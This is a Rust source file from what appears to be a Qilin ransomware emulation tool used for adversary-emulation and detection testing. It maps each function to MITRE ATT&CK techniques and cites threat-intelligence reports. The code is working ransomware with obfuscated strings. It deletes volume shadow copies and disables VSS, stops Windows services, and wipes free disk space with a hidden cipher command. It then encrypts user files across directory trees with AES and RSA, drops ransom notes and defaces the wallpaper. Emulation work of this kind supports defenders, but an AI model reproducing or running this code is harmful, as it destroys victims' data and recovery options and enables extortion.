use rsa::RsaPublicKey;
use std::collections::VecDeque;
use std::env;
use std::error::Error;
use std::ffi::OsString;
use std::fs::{self};
use std::os::windows::ffi::OsStrExt;
use std::path::Path;
use std::sync::{Arc, Mutex, atomic::{AtomicBool, AtomicU16, Ordering}};
use std::time::Duration;
use winapi::um::winnt::WCHAR;
use windows::core::PCWSTR;
use windows::Win32::Foundation::{ERROR_SERVICE_DOES_NOT_EXIST, ERROR_MORE_DATA};
use windows::Win32::System::Services::{
    CloseServiceHandle, ControlService, EnumDependentServicesW, OpenSCManagerW, OpenServiceW, QueryServiceStatusEx, 
    ENUM_SERVICE_STATUSW, ENUM_SERVICE_TYPE, SC_HANDLE, SC_MANAGER_ALL_ACCESS, SC_STATUS_PROCESS_INFO, 
    SERVICES_ACTIVE_DATABASE, SERVICE_ACTIVE, SERVICE_CONTROL_STOP, SERVICE_ENUMERATE_DEPENDENTS, 
    SERVICE_QUERY_STATUS, SERVICE_STATUS, SERVICE_STATUS_CURRENT_STATE, SERVICE_STATUS_PROCESS, SERVICE_STOP, 
    SERVICE_STOPPED, SERVICE_STOP_PENDING
};
use windows_registry::{CURRENT_USER, Key};

use encryptliterals::{esl};
use crate::config::Host;
#[cfg(debug_assertions)]
use crate::encrypt;
use crate::encrypt::encrypt;
use crate::logging::{log_error, log_info, log_debug};
use crate::proc::exec_program;

const IMAGE_DATA: &[u8] = include_bytes!("../assets/wallpaper.png");

pub const ENUMERATE_ONLY:u32 = 0; // enumerate files only - no encryption/decryption
pub const ENUMERATE_AND_ENCRYPT:u32 = 1;

#[cfg(debug_assertions)]
pub const ENUMERATE_AND_DECRYPT:u32 = 2;

/*
 * deface:
 *      About:
 *          Writes the embedded ransom wallpaper to disk and performs the necessary registry modifications to
 *          change the wallpaper.
 *      Result:
 *          Changed wallpaper.
 *      MITRE ATT&CK Techniques:
 *          T1112: Modify Registry 
 *          T1491.001: Defacement: Internal Defacement
 *      CTI:
 *          https://blog.talosintelligence.com/uncovering-qilin-attack-methods-exposed-through-multiple-cases/
 *          https://www.ahnlab.com/en/contents/content-center/35984
 */
pub fn deface() {
    let temppath = env::var(&format!("{}", esl!("temp"))).expect(&format!("{}", esl!("TEMP environment variable not found")));
    let img_path = temppath + &format!("{}", esl!("\\esdfgl.png"));
    let path_buf = Path::new(&img_path);
    log_info(format!("{}{:?}", esl!("Writing ransom wallpaper to temp dir: "), img_path));
    match fs::write(path_buf, IMAGE_DATA) {
        Ok(o) => o,
        Err(e) => {
            log_error(format!("{}{:?}", esl!("Unable to write wallpaper to %temp% directory. Error output: "), e));
            return;
        }
    };

    let wallreg = set_registry_key_string(&format!("{}", esl!("Control Panel\\Desktop")), &format!("{}", esl!("WallPaper")), &img_path, CURRENT_USER);
    if wallreg == true {
        log_info(String::from(esl!("Successfully changed registry key and changed wallpaper")));
    }
    else {
        log_error(String::from(esl!("Unable to change value of WallPaper registry key. See log for more info")));
    }
}

/*
 * disk_wipe:
 *      About:
 *          Overwrites free space on disk using the "cipher /w:" command and PowerShell to overwrite deleted data.
 *      Result:
 *          Overwritten free space and deleted data.
 *      MITRE ATT&CK Techniques:
 *          T1561.001: Disk Wipe: Disk Content Wipe
 *      CTI:
 *          https://www.picussecurity.com/resource/blog/qilin-ransomware
 */
pub fn disk_wipe(target: &str) {
    if target != "" {
        log_info(format!("{}{}", esl!("Wiping extra space on disk: "), target));
        let wipe_output = exec_program(&format!("{}", esl!("Powershell")), &format!("{}{}{}", esl!("Start-Process cipher /w:"), target, esl!(" -WindowStyle Hidden")));
        if wipe_output.is_ok() {
            log_info(format!("{}{}", esl!("Successfully kicked off cipher for disk: "), target));
        }
        else if wipe_output.is_err() {
            log_info(format!("{}{}{}{:?}", esl!("Unable to start cipher for disk: "), target, esl!(". Error output: "), wipe_output.err()));
        }
    }
    else {
        log_error(format!("{}", esl!("Unable to process wipe for drive passed drive. Passed disk mount is empty.")));
    }
}

#[cfg(feature = "detections-only")]
pub fn set_registry_key_dword(regkeydir: &str, regkey: &str, keyvalue: u32, keydom: &Key) -> bool
{
    let key = match keydom.create(regkeydir) {
        Ok(reg) => reg,
        Err(e) => {
            log_error(format!("{}{:?}{}{:?}", esl!("Unable to access registry key directory: "), regkeydir, esl!(". Error output: "), e));
            return false;
        }
    };
    log_debug(format!("{}{:?}", esl!("Loading reg key "), &regkeydir));

    match key.set_u32(regkey, keyvalue) {
        Ok(_) => {
            log_info(format!("{}{:?}{}{:?}", esl!("Successfully changed registry key "), regkey, esl!(" to value "), keyvalue));
            return true;
        }
        Err(e) => {
            log_error(format!("{}{:?}{}{:?}{}{:?}", esl!("Unable to change value of registry key "), regkey, esl!(" with value of "), keyvalue, esl!(". Error output as follows: "), e));
            return false;
        }
    };
}

pub fn set_registry_key_string(regkeydir: &str, regkey: &str, keyvalue: &str, keydom: &Key) -> bool
{
    let key = match keydom.create(regkeydir) {
        Ok(reg) => reg,
        Err(e) => {
            log_error(format!("{}{:?}{}{:?}", esl!("Unable to access registry key directory: "), regkeydir, esl!(". Error output: "), e));
            return false;
        }
    };
    log_debug(format!("{}{:?}", esl!("Loading reg key "), &regkeydir));

    match key.set_string(regkey, keyvalue) {
        Ok(_) => {
            log_info(format!("{}{:?}{}{:?}", esl!("Successfully changed registry key "), regkey, esl!(" to value "), keyvalue));
            return true;
        }
        Err(e) => {
            log_error(format!("{}{:?}{}{:?}{}{:?}", esl!("Unable to change value of registry key "), regkey, esl!(" with value of "), keyvalue, esl!(". Error output as follows: "), e));
            return false;
        }
    };
}

/**
 * disable_vss:
 *      About:
 *          Uses net.exe, wmic.exe, and vssadmin.exe to delete shadow copies, stop the Volume Shadow Copy Service (VSS),
 *          and disable VSS.
 *      Result:
 *          Deleted shadow copies and disabled VSS.
 *      MITRE ATT&CK Techniques:
 *          T1490: Inhibit System Recovery
 *          T1489: Service Stop
 *      CTI:
 *          https://blog.talosintelligence.com/uncovering-qilin-attack-methods-exposed-through-multiple-cases/
 *          https://www.halcyon.ai/blog/new-qilin-b-ransomware-variant-boasts-enhanced-encryption-and-defense-evasion
 *          https://www.picussecurity.com/resource/blog/qilin-ransomware
 *          https://www.ahnlab.com/en/contents/content-center/35984
 */
pub fn disable_vss() {
    let service_start = exec_program(&format!("{}", esl!("net.exe")), &format!("{}", esl!("start vss")));
    if service_start.is_err() {
        log_error(format!("{}{:?}", esl!("Unable to start the vss service. Exited with the following output: "), service_start));
        return;
    }
    else if service_start.is_ok() {
        log_info(format!("{}{:?}", esl!("Started VSS service. Output: "), service_start));
    }
    
    let service_start_type = exec_program(&format!("{}", esl!("WMIC.exe")), &format!("{}", esl!("service where name='vss' call ChangeStartMode Manual")));
    if service_start_type.is_err() {
        log_error(format!("{}{:?}", esl!("Unable to set VSS start type to Manual. Error as follows: "), service_start_type));
    }
    else if service_start_type.is_ok() {
        log_info(format!("{}{:?}", esl!("Changed VSS service start type to Manual. Output: "), service_start_type));
    }

    let vss_delete = exec_program(&format!("{}", esl!("vssadmin.exe")), &format!("{}", esl!("Delete Shadows /all /quiet")));
    if vss_delete.is_err() {
        log_error(format!("{}{:?}", esl!("Unable to delete volume shadow copies. Error as follows: "), vss_delete));
    }
    else if vss_delete.is_ok() {
        log_info(format!("{}{:?}", esl!("Deleted Volume Shadow Copies successfully. Output: "), vss_delete));
    }
    
    let service_stop = exec_program(&format!("{}", esl!("net.exe")), &format!("{}", esl!("stop vss")));
    if service_stop.is_err() {
        log_error(format!("{}{:?}", esl!("Unable to stop VSS service. Error as follows: "), service_stop));
    }
    else if service_stop.is_ok() {
        log_info(format!("{}{:?}", esl!("Stopped VSS service successfully. Output: "), service_stop));
    }

    let service_disable = exec_program(&format!("{}", esl!("WMIC.exe")), &format!("{}", esl!("service where name='vss' call ChangeStartMode Disabled")));
    if service_disable.is_err() {
        log_error(format!("{}{:?}", esl!("Unable to set VSS start type to Disabled. Error as follows: "), service_disable));
    }
    else if service_disable.is_ok() {
        log_info(format!("{}{:?}", esl!("Set VSS service to disabled start type successfully. Output: "), service_disable));
    }
}

/**
 * terminate_services:
 *      About:
 *          Stops the services provided in the servicelist argument.
 *      Result:
 *          Terminated services.
 *      MITRE ATT&CK Techniques:
 *          T1489: Service Stop
 *      CTI:
 *          https://blog.talosintelligence.com/uncovering-qilin-attack-methods-exposed-through-multiple-cases/
 *          https://www.halcyon.ai/blog/new-qilin-b-ransomware-variant-boasts-enhanced-encryption-and-defense-evasion
 *          https://www.picussecurity.com/resource/blog/qilin-ransomware
 *          https://www.ahnlab.com/en/contents/content-center/35984
 */
pub fn terminate_services(servicelist: &Vec<String>) {
    log_info(format!("{}{:?}", esl!("Attempting to terminate services: "), servicelist));

    let h_scm = unsafe {
        match OpenSCManagerW(PCWSTR::null(), SERVICES_ACTIVE_DATABASE, SC_MANAGER_ALL_ACCESS) {
            Ok(h) => {
                if h.is_invalid() {
                    log_error(String::from(esl!("OpenSCManagereW returned invalid handle.")));
                    return;
                }
                else {
                    h
                }
            }
            Err(e) => {
                log_error(format!("{}{}", esl!("Failed to connect to the local Service Control Manager: "), e));
                return;
            }
        }
    };
    log_info(String::from(esl!("Connected to local Service Control Manager successfully!")));

    for service_name in servicelist {
        //kill services here
        unsafe { stop_service(h_scm, &service_name) };
    }
    let _ = unsafe {CloseServiceHandle(h_scm)};
}

unsafe fn stop_dependent_services(h_scm: SC_HANDLE, h_svc: SC_HANDLE, service_name: &String) {
    // Get required buffer size
    let mut bytes_needed = 0u32;
    let mut num_svcs = 0u32;
    match unsafe { EnumDependentServicesW(h_svc, SERVICE_ACTIVE, None, 0, &mut bytes_needed, &mut num_svcs) } {
        Ok(_) => {
            // If the API call succeeds with 0-length buffer, then there are no dependent services
            log_info(format!("{}{}", esl!("Service has no dependents: "), service_name));
            return;
        },
        Err(e) => {
            if e.code().0 != ERROR_MORE_DATA.to_hresult().0 {
                log_error(format!("{}{}", esl!("EnumDependentServicesW call failed with unexpected error code: "), e));
                return;
            }
        }
    }

    // Allocate buffer and get dependency information
    let mut buffer = vec![0u8; bytes_needed as usize];
    match unsafe { EnumDependentServicesW(h_svc, SERVICE_ACTIVE, Some(buffer.as_mut_ptr() as *mut ENUM_SERVICE_STATUSW), bytes_needed, &mut bytes_needed, &mut num_svcs) } {
        Ok(_) => {},
        Err(e) => {
            log_error(format!("{}{}", esl!("EnumDependentServicesW call failed (second time). Error code: "), e));
            return;
        }
    }
    log_debug(format!("{}{}", esl!("Dependent services found: "), num_svcs));
    let start_ptr = buffer.as_mut_ptr() as *const ENUM_SERVICE_STATUSW;
    for i in 0..num_svcs {
        // Stop dependent services
        let ess_ptr = unsafe { start_ptr.add(i as usize) } as *mut ENUM_SERVICE_STATUSW;
        let dep_svc_name = match unsafe { (*ess_ptr).lpServiceName.to_string() } {
            Ok(s) => s,
            Err(e) => {
                log_error(format!("{}{}", esl!("Failed to convert name to string for dependent service: "), e));
                continue;
            }
        };
        log_debug(format!("{}{}", esl!("Handling dependent service: "), dep_svc_name));
        unsafe { stop_service(h_scm, &dep_svc_name) };
    }
}

unsafe fn stop_service(h_scm: SC_HANDLE, service_name: &String) {
    // Get handle to service
    let svc_name_wstr: Vec<WCHAR> = OsString::from(service_name).encode_wide().chain(Some(0)).collect();
    let h_svc = match unsafe { OpenServiceW(h_scm, PCWSTR::from_raw(svc_name_wstr.as_ptr()), SERVICE_QUERY_STATUS | SERVICE_STOP | SERVICE_ENUMERATE_DEPENDENTS) } {
        
        Ok(h) => {
            if h.is_invalid() {
                log_error(format!("{}{}", esl!("OpenServiceW returned invalid handle for service: "), service_name));
                return;
            } else {
                log_info(format!("{}{}", esl!("Successfully stopped service: "), service_name));
                h
            }
        },
        Err(e) => {
            if e.code().0 == ERROR_SERVICE_DOES_NOT_EXIST.to_hresult().0 {
                log_info(format!("{}{}", esl!("service does not exist. Skipping: "), service_name));
            } else {
                log_error(format!("{}{}: {}", esl!("Failed to open service "), service_name, e));
            }
            return;
        }
    };

    // check if service is stopped
    let mut buffer = vec![0u8; std::mem::size_of::<SERVICE_STATUS_PROCESS>() as usize];
    let mut bytes_needed = 0u32;
    let mut ssp: SERVICE_STATUS_PROCESS = match unsafe { QueryServiceStatusEx(
        h_svc,
        SC_STATUS_PROCESS_INFO,
        Some(&mut buffer),
        &mut bytes_needed
    ) } {
        Ok(_) => {
            unsafe { std::ptr::read(buffer.as_ptr() as *const _) }
        },
        Err(e) => {
            log_error(format!("{}{}.", esl!("Failed to call QueryServiceStatusEx. Error code: "), e.code().0));
            let _ = unsafe { CloseServiceHandle(h_svc) };
            return;
        }
    };

    if ssp.dwCurrentState == SERVICE_STOPPED {
        // Service is stopped and doesn't need further action
        log_info(format!("{}{}", esl!("Service is already stopped. Skipping: "), service_name));
        let _ = unsafe { CloseServiceHandle(h_svc) };
        return;
    } 
    else if ssp.dwCurrentState == SERVICE_STOP_PENDING {
        // If stop is currently pending, wait between 1 to 10 seconds, depending on wait hint
        log_info(format!("{}{}", esl!("service is already pending stop. Waiting for: "), service_name));
        let wait_time: u64 = {
            let interval = ssp.dwWaitHint / 10;
            if interval < 1000 {
                1000
            } else if interval > 10000 {
                10000
            } else {
                interval as u64
            }
        };
        std::thread::sleep(std::time::Duration::from_millis(wait_time));

        ssp = match unsafe { QueryServiceStatusEx(
            h_svc,
            SC_STATUS_PROCESS_INFO,
            Some(&mut buffer),
            &mut bytes_needed
        ) } {
            Ok(_) => {
                unsafe { std::ptr::read(buffer.as_ptr() as *const _) }
            },
            Err(e) => {
                log_error(format!("{} {}.", esl!("Failed to call QueryServiceStatusEx after service stop wait. Error code:"), e.code().0));
                let _ = unsafe { CloseServiceHandle(h_svc) };
                return;
            }
        };

        if ssp.dwCurrentState == SERVICE_STOPPED {
            log_info(format!("{}{}", esl!("Service stopped successfully: "), service_name));
        } else {
            log_error(format!("{}{}", esl!("Service stop timed out for: "), service_name));
        }
    }
    else {
        // Service needs stopping
        unsafe { stop_dependent_services(h_scm, h_svc, service_name) };

        // Send stop code to service
        let mut service_status = SERVICE_STATUS {
            dwServiceType: ENUM_SERVICE_TYPE{0: 0},
            dwCurrentState: SERVICE_STATUS_CURRENT_STATE{0: 0},
            dwControlsAccepted: 0u32,
            dwWin32ExitCode: 0u32,
            dwServiceSpecificExitCode: 0u32,
            dwCheckPoint: 0u32,
            dwWaitHint: 0u32,
        };
        match unsafe { ControlService(h_svc, SERVICE_CONTROL_STOP, &mut service_status) } {
            Ok(_) => {

                // Wait for service to stop
                if service_status.dwCurrentState != SERVICE_STOPPED {
                    let wait_time: u32 = {
                        if service_status.dwWaitHint < 1000 {
                            1000
                        } else if service_status.dwWaitHint > 10000 {
                            10000
                        } else {
                            service_status.dwWaitHint
                        }
                    };
                    unsafe { wait_for_svc_stop(h_svc, wait_time, 30000) }; // 30 second max timeout
                } else {
                    log_info(String::from(esl!("Service stopped successfully!")));
                }
            },
            Err(e) => {
                log_error(format!("{}{}.", esl!("Failed to call ControlService: Error code "), e.code().0));
                let _ = unsafe { CloseServiceHandle(h_svc) };
                return;
            }
        }
    }
    let _ = unsafe { CloseServiceHandle(h_svc) };
}

unsafe fn wait_for_svc_stop(h_svc: SC_HANDLE, wait_hint: u32, max_wait_ms: u32) {
    let mut total_time_waited = 0u32;
    let mut buffer = vec![0u8; std::mem::size_of::<SERVICE_STATUS_PROCESS>() as usize];
    let mut bytes_needed = 0u32;
    while total_time_waited < max_wait_ms {
        std::thread::sleep(std::time::Duration::from_millis(wait_hint as u64));
        total_time_waited += wait_hint;
        match unsafe { QueryServiceStatusEx(h_svc, SC_STATUS_PROCESS_INFO, Some(&mut buffer), &mut bytes_needed) } {
            Ok(_) => {
                let ssp: SERVICE_STATUS_PROCESS = unsafe { std::ptr::read(buffer.as_ptr() as *const _) };
                if ssp.dwCurrentState == SERVICE_STOPPED {
                    return;
                }
            },
            Err(e) => {
                log_error(format!("{}{}.", esl!("Failed to wait for service. QueryServiceStatusEx error code: "), e.code().0));
                return;
            }
        }
    }
}

fn is_valid_processing_option(option: u32) -> bool {
    let options = vec![
        ENUMERATE_ONLY, 
        ENUMERATE_AND_ENCRYPT,

        #[cfg(debug_assertions)]
        ENUMERATE_AND_DECRYPT,
    ];
    return options.contains(&option);
}

/**
 * enumerate_and_encrypt:
 *      About:
 *          Enumerates and encrypts target files with AES-256-CTR using randomly generated key.
 *          Base64-encodes and RSA-encrypts AES keys using the provided public key.
 *          Appends IV and RSA-encrypted key to end of file.
 *          Appends extension to file name.
 *      Result:
 *          Vector of encrypted files, otherwise Error
 *      MITRE ATT&CK Techniques:
 *          T1486: Data Encrypted for Impact
 *      CTI:
 *          https://www.hhs.gov/sites/default/files/qilin-threat-profile-tlpclear.pdf
 *          https://www.halcyon.ai/blog/new-qilin-b-ransomware-variant-boasts-enhanced-encryption-and-defense-evasion
 *          https://www.picussecurity.com/resource/blog/qilin-ransomware
 *          https://www.ahnlab.com/en/contents/content-center/35984
 */
pub fn enumerate_and_encrypt(pool: &rayon::ThreadPool, host: &Host, tasks: &Vec<String>, public_key: &RsaPublicKey) -> Result<Vec<String>, Box<dyn Error>> {
    perform_tasks(pool, host, tasks, public_key, ENUMERATE_AND_ENCRYPT)
}

#[cfg(debug_assertions)]
pub fn enumerate_and_decrypt(pool: &rayon::ThreadPool, host: &Host, tasks: &Vec<String>, public_key: &RsaPublicKey) -> Result<Vec<String>, Box<dyn Error>> {
    perform_tasks(pool, host, tasks, public_key, ENUMERATE_AND_DECRYPT)
}

pub fn perform_tasks(pool: &rayon::ThreadPool, host: &Host, tasks: &Vec<String>, public_key: &RsaPublicKey, process_option: u32) -> Result<Vec<String>, Box<dyn Error>> {
    if !is_valid_processing_option(process_option) {
        Err(format!("{}: {}", esl!("Unsupported processing option: "), process_option))?
    }

    // Set starting directories
    let workload = Arc::new(Mutex::new(VecDeque::from(tasks.clone())));

    // Will contain all of the encrypted files
    let processed_files = Arc::new(Mutex::new(Vec::<String>::new()));

    // Number of threads actively working on enumeration/encryption
    let active_thread_count = AtomicU16::new(0);

    // Will be set to true if workload is empty and active_thread_count is 0.
    let finished = AtomicBool::new(false);

    let directory_blacklist = host.get_directory_blacklist();
    let file_blacklist = host.get_file_blacklist();
    let file_extension_blacklist = host.get_file_extensions_blacklist();
    let encrypted_extension = host.get_encrypted_extension();
    let ransom_note_contents = host.get_ransom_note_contents();

    // Kick off worker threads
    let workload_queue = workload.clone();
    pool.broadcast(|_| {
        let mut active: bool = false;
        loop {
            // grab directory from workload
            let to_process = { // hold workload_lock until we finished incrementing/decrementing active_thread_count
                let mut workload_lock = workload.lock().unwrap();
                match workload_lock.pop_front() {
                    Some(dir) => {
                        if !active {
                            active = true;
                            active_thread_count.fetch_add(1, Ordering::SeqCst);
                        }
                        dir
                    },
                    None => {
                        // if workload is currently empty and we are active, set active to false and decrement active_thread_count
                        if active {
                            active = false;
                            if active_thread_count.fetch_sub(1, Ordering::SeqCst) == 1 {
                                // if we are the last active thread, then enumeration/encryption is complete
                                finished.store(true, Ordering::Relaxed);
                            }
                        }
                        String::from("")
                    }
                }
                // workload_lock released here
            };

            if to_process.len() > 0 {
                // process directory
                let mut processed = walk_dir(
                    &workload_queue,
                    to_process,
                    &directory_blacklist, 
                    &file_blacklist, 
                    &file_extension_blacklist, 
                    &encrypted_extension, 
                    &ransom_note_contents,
                    public_key,
                    process_option
                );

                // add processed files to processed_files
                processed_files.lock().unwrap().append(&mut processed);
            } else if finished.load(Ordering::Relaxed) {
                break;
            } else {
                std::thread::sleep(Duration::from_millis(200));
            }
        }
    });

    // Check every 2 seconds until finished
    loop {
        if finished.load(Ordering::Relaxed) {
            log_info(String::from(esl!("Finished enumerating and processing.")));
            break;
        } else {
            std::thread::sleep(Duration::from_secs(2));
        }
    }

    match Arc::try_unwrap(processed_files) {
        Ok(o) => Ok(o.into_inner()?),
        Err(_) => Err(String::from(esl!("Failed to access processed files vector from arc mutex")))?
    }
}

fn walk_dir(
    workload_queue: &Arc<Mutex<VecDeque<String>>>,
    crawl_start: String,
    directory_blacklist: &Vec<String>, 
    file_blacklist: &Vec<String>, 
    file_extension_blacklist: &Vec<String>,
    encrypted_extensions: &String,
    ransom_note_contents: &str,
    public_key: &RsaPublicKey,
    process_option: u32
) -> Vec<String> {
    let mut processed_files: Vec<String> = Vec::new();
    let mut to_process: Vec<String> = Vec::new();

    #[cfg(debug_assertions)]
    let private_key = match encrypt::get_rsa_private_key() {
        Ok(k) => k,
        Err(e) => {
            log_error(format!("{}{:?} ", esl!("Failed to get private key: "), e));
            return processed_files;
        }
    };

    log_debug(format!("{}{}", esl!("Getting contents of: "), crawl_start));
    if let Ok(entries) = fs::read_dir(&crawl_start) {
        for entry in entries {
            if let Ok(entry) = entry {
                if let Ok(file_type) = entry.file_type() {
                    let file_name = match entry.file_name().into_string()  {
                        Ok(s) => s.to_lowercase(),
                        Err(_) => {
                            log_error(format!("{}{:?} ", esl!("Filepath entry could not be converted to a string: "), entry));
                            continue
                        }
                    };
                    let path = entry.path();
                    let file_path = match path.to_str() {
                        Some(s) => s.to_string(),
                        None => {
                            log_error(format!("{}{:?}", esl!("File path could not be converted to a string: "), path));
                            continue
                        }
                    };

                    // If directory is a valid target, add it to the workload
                    if file_type.is_dir() && !directory_blacklist.contains(&file_name) {
                        workload_queue.lock().unwrap().push_back(file_path);
                    } else if file_type.is_file() {
                        match process_option {
                            #[cfg(debug_assertions)]
                            ENUMERATE_AND_DECRYPT => {
                                let file_extension = match path.extension() {
                                    Some(s) => match s.to_os_string().into_string(){
                                        Ok(f) => f.to_lowercase(),
                                        Err(_) => continue
                                    },
                                    None => continue
                                };
                                if file_extension.eq_ignore_ascii_case(encrypted_extensions) {
                                    log_debug(format!("{}{}{}", esl!("Found valid target file: "), file_path, esl!(". Decrypting...")));
                                    to_process.push(file_path.clone());
                                }    
                            },
                            _ => {
                                if !file_blacklist.contains(&file_name) {
                                    let file_extension = match path.extension() {
                                        Some(s) => match s.to_os_string().into_string(){
                                            Ok(f) => f.to_lowercase(),
                                            Err(_) => continue
                                        },
                                        None => continue
                                    };
                                    if !file_extension_blacklist.contains(&file_extension) && !file_extension.eq_ignore_ascii_case(encrypted_extensions) {
                                        log_debug(format!("{}{}{}", esl!("Found valid target file: "), file_path, esl!(". Encrypting...")));
                                        match process_option {
                                            ENUMERATE_ONLY => {
                                                processed_files.push(file_path.clone());
                                            },
                                            _ => {
                                                // prioritize adding new directories to workload before starting to encrypt/decrypt anything
                                                to_process.push(file_path.clone());
                                            },
                                        }
                                    }
                                }
                            }
                        }
                    }
                }
            }
        }
    }

    // Encrypt/decrypt files, if any
    for file_path in to_process {
        match process_option {
            ENUMERATE_AND_ENCRYPT => {
                match encrypt(&file_path, public_key, encrypted_extensions.as_str()) {
                    Ok(_) => {
                        log_debug(format!("{} {}", esl!("Encrypted and renamed"), file_path));
                        processed_files.push(file_path.clone());
                    },
                    Err(e) => {
                        log_error(format!("{}{}: {}", esl!("Failed to encrypt and rename "), file_path, e));
                    }
                };
            },
            #[cfg(debug_assertions)]
            ENUMERATE_AND_DECRYPT => {
                match encrypt::decrypt(&file_path, public_key, &private_key) {
                    Ok(_) => {
                        log_debug(format!("{} {}", esl!("Decrypted and removed extension from"), file_path));
                        processed_files.push(file_path.clone());
                    },
                    Err(e) => {
                        log_error(format!("{}{}: {}", esl!("Failed to decrypt and restore "), file_path, e));
                    }
                };
            }
            _ => {},
        }
    }

    // Handle ransom note
    let note_path = crawl_start.to_string() + "\\ransom.txt";
    match process_option {
        ENUMERATE_AND_ENCRYPT => {
            match fs::write(note_path, &ransom_note_contents) {
                Ok(_) => {
                    log_debug(format!("{}{:?}", esl!("Wrote ransom note to directory: "), crawl_start));
                },
                Err(e) => {
                    log_error(format!("{}{:?}{}{}", esl!("Failed to write ransom note to directory: "), crawl_start, esl!(". Error output: "), e));
                }
            }
        },
        #[cfg(debug_assertions)]
        ENUMERATE_AND_DECRYPT => {
            match fs::exists(note_path.clone()) {
                Ok(e) => {
                    if e {
                        match fs::remove_file(note_path.clone()) {
                            Ok(_) => log_debug(format!("{} {}", esl!("Ransom note removed from"), note_path)),
                            Err(e) => log_error(format!("{} {} : {:?}", esl!("Ransom note was NOT removed from"), note_path, e))
                        }
                    }
                },
                Err(e) => {
                    log_error(format!("{}{:?}{}{}", esl!("Failed to look for ransom note in directory: "), crawl_start, esl!(". Error output: "), e));
                }
            }
            
        },
        _ => {},
    }
    
    return processed_files;
}

// Commented out for public release
/*
#[cfg(test)]
mod tests {
    use super::*;
    use std::fs::{File, create_dir, remove_dir_all, read, read_to_string, write};
    use std::io::Read;
    use std::path::Path;
    use crate::config::parse_config;
    use crate::encrypt::{get_rsa_public_key, get_rsa_private_key, decrypt};
    use serial_test::serial;

    #[cfg(target_os = "windows")]
    #[test]
    #[serial]
    fn test_enumerate_single_file() {
        let config = parse_config().unwrap();
        let h = Host::new(config);
        let dir = ".\\qilintest";
        let path = ".\\qilintest\\filetest.txt";
        let public_key = get_rsa_public_key().unwrap();
        
        if Path::new(dir).exists() {
            remove_dir_all(dir).unwrap();
        }
        create_dir(dir).unwrap();
        File::create(path).unwrap();

        let pool = rayon::ThreadPoolBuilder::new().num_threads(5).build().unwrap();
        let tasks = vec![".\\qilintest".to_string()];
        let files = perform_tasks(&pool, &h, &tasks, &public_key, ENUMERATE_ONLY).unwrap();

        assert!(files.contains(&path.to_string().to_lowercase()));

        remove_dir_all(dir).unwrap();
    }

    // Test ransom note drop and file got encrypted
    #[cfg(target_os = "windows")]
    #[test]
    #[serial]
    fn test_ransom_note_drop_and_encrypt_single_file() {
        let config = parse_config().unwrap();
        let h = Host::new(config);
        let dir = ".\\qilintest";
        let path = ".\\qilintest\\filetest.txt";
        let public_key = get_rsa_public_key().unwrap();
        let private_key = get_rsa_private_key().unwrap();
        let plaintext = b"hello world! this is my plaintext.";

        if Path::new(dir).exists() {
            remove_dir_all(dir).unwrap();
        }
        create_dir(dir).unwrap();
        File::create(path).unwrap();
        write(path, plaintext).unwrap();

        let pool = rayon::ThreadPoolBuilder::new().num_threads(5).build().unwrap();
        let tasks = vec![".\\qilintest".to_string()];
        let _files = perform_tasks(&pool, &h, &tasks, &public_key, ENUMERATE_AND_ENCRYPT).unwrap();

        // Verify ransom note exists
        let ransom = dir.to_owned() + "\\ransom.txt";
        let ransom_path = Path::new(&ransom);
        assert!(ransom_path.exists());

        // Verify ransom note contents are valid
        let mut note = File::open(ransom_path).expect("Error opening ransom note");
        let mut contents = String::from("");
        note.read_to_string(&mut contents).unwrap();
        assert_eq!(contents, h.get_ransom_note_contents());

        // Test file exists and got encrypted properly
        let path_with_extension = format!("{}.{}", path.to_owned(), &h.get_encrypted_extension());
        assert!(Path::new(&path_with_extension).exists());
        decrypt(&path_with_extension, &public_key, &private_key).unwrap();
        assert!(!Path::new(&path_with_extension).exists());
        assert!(Path::new(&path).exists());
        let decrypted_contents = read_to_string(&path).expect("Unable to read decrypted file");
        assert_eq!(plaintext, decrypted_contents.as_bytes()); 
        
        remove_dir_all(dir).unwrap();
    }

    #[cfg(target_os = "windows")]
    #[test]
    #[serial]
    fn test_full_encrypt() {
        /*
         * Test file structure:
         *      ./qilintestenumenc
         *          file.txt
         *          file2.txt
         *          ntuser.dat // SKIP
         *          log.themepack // SKIP
         *          dir1/
         *              file.ico //SKIP
         *              ntuser.ini // SKIP
         *          dir2/
         *              file.doc
         *              gooddir/
         *                  file.txt
         *                  dira/
         *                      file.pdf
         *                      file.log
         *                      dirb/
         *                          file.jpg
         *              application data/ // SKIP
         *                  file.txt
         *          dir3/
         *          files/
         *              mozilla/ // SKIP
         *              file.pptx
         *              file.bat // SKIP
         *              thumbs.db // SKIP
         *          System Volume Information // SKIP
         *              dir1/
         *                  file.pdf
         *                  file.log
         *              dir2/
         *          Intel/ //SKIP
         *              file.txt
         *          Program Files/ // SKIP
         *              file.txt
         */
        
         // Set up test environment
         let start_dir = ".\\qilintestenumenc";

        let directories = vec![
            ".\\qilintestenumenc", 
            ".\\qilintestenumenc\\dir1",
            ".\\qilintestenumenc\\dir2",
            ".\\qilintestenumenc\\dir2\\gooddir",
            ".\\qilintestenumenc\\dir2\\gooddir\\dira",
            ".\\qilintestenumenc\\dir2\\gooddir\\dira\\dirb",
            ".\\qilintestenumenc\\dir2\\application data",
            ".\\qilintestenumenc\\dir3",
            ".\\qilintestenumenc\\files",
            ".\\qilintestenumenc\\files\\mozilla",
            ".\\qilintestenumenc\\System Volume Information",
            ".\\qilintestenumenc\\System Volume Information\\dir1",
            ".\\qilintestenumenc\\System Volume Information\\dir2",
            ".\\qilintestenumenc\\Intel",
            ".\\qilintestenumenc\\Program Files",
        ];

        let files = vec![
            ".\\qilintestenumenc\\ntuser.dat", // SKIP
            ".\\qilintestenumenc\\log.themepack", // SKIP
            ".\\qilintestenumenc\\file.txt",
            ".\\qilintestenumenc\\file2.txt",
            ".\\qilintestenumenc\\dir1\\file.ico", // SKIP
            ".\\qilintestenumenc\\dir1\\ntuser.ini", // SKIP
            ".\\qilintestenumenc\\dir2\\file.doc",
            ".\\qilintestenumenc\\dir2\\gooddir\\file.txt",
            ".\\qilintestenumenc\\dir2\\gooddir\\dira\\file.pdf",
            ".\\qilintestenumenc\\dir2\\gooddir\\dira\\file.log",
            ".\\qilintestenumenc\\dir2\\gooddir\\dira\\dirb\\file.jpg",
            ".\\qilintestenumenc\\dir2\\application data\\file.txt", // SKIP
            ".\\qilintestenumenc\\files\\file.pptx",
            ".\\qilintestenumenc\\files\\file.bat", // SKIP
            ".\\qilintestenumenc\\files\\thumbs.db", // SKIP
            ".\\qilintestenumenc\\System Volume Information\\dir1\\file.pdf", // SKIP
            ".\\qilintestenumenc\\System Volume Information\\dir1\\file.log", // SKIP
